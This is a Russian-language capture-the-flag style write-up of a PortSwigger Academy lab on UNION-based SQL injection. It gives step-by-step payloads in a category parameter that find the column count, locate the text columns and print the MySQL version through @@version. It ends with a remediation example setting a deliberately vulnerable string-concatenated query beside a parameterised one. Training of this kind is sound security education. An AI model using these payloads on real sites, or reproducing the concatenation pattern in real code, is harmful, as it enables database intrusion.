# SQL Injection: Определение версии БД на MySQL и Microsoft

**Сложность:** Practitioner
**Источник:** PortSwigger Web Security Academy
**Уязвимость:** SQL Injection (UNION-based)

## 🎯 Цель
Вывести версию базы данных (MySQL или Microsoft SQL Server) через уязвимый параметр фильтрации категорий.

## 🔍 Шаг 1: Определение количества колонок (Специфика MySQL)
При попытке использовать `ORDER BY` с комментарием `--` сервер возвращал ошибку `500 Internal Server Error`. Это связано с тем, что в MySQL комментарий `--` требует обязательного наличия пробела после себя (который может обрезаться при передаче через URL). 

Решение: использовать символ `#` (или `%23` в URL) для комментирования.
* `category=Pets' ORDER BY 1#` (успех, товары отображаются)
* `category=Pets' ORDER BY 2#` (успех)
* `category=Pets' ORDER BY 3#` (ошибка 500)

*Вывод: в запросе 2 колонки.*

## 🔍 Шаг 2: Поиск текстовой колонки
Проверяем, какие колонки принимают текст:
* `category=Pets' UNION SELECT 'a', NULL#` (успех)
* `category=Pets' UNION SELECT NULL, 'a'#` (успех)
*Вывод: обе колонки текстовые.*

## ⚔️ Шаг 3: Получение версии БД
В MySQL и Microsoft SQL Server для получения версии используется системная переменная `@@version` (в MySQL также доступна пользовательская `@version`, но она не гарантирует версию сервера).

**Payload:**
`category=Pets' UNION SELECT @@version, NULL#`

*Результат: на странице отображается строка версии СУБД (`8.0.42-0ubuntu0.20.04.1`).*

![Решение лаборатории №5](./04-mysql-mssql-version-solved.png)

## 🛡️ Как это исправить (Remediation)
Использовать параметризованные запросы (Prepared Statements). Пользовательский ввод не должен конкатенироваться со строкой SQL-запроса.

*Пример на Python (библиотека `sqlite3`):*
```python
import sqlite3

# УЯЗВИМО (конкатенация строк):
def get_products_vulnerable(user_input):
    query = f"SELECT * FROM products WHERE category = '{user_input}'"
    # cursor.execute(query) ...

# БЕЗОПАСНО (параметризованный запрос):
def get_products_secure(user_input):
    # Знак '?' — это плейсхолдер. Ввод обрабатывается строго как данные.
    query = "SELECT * FROM products WHERE category = ?"
    cursor.execute(query, (user_input,))
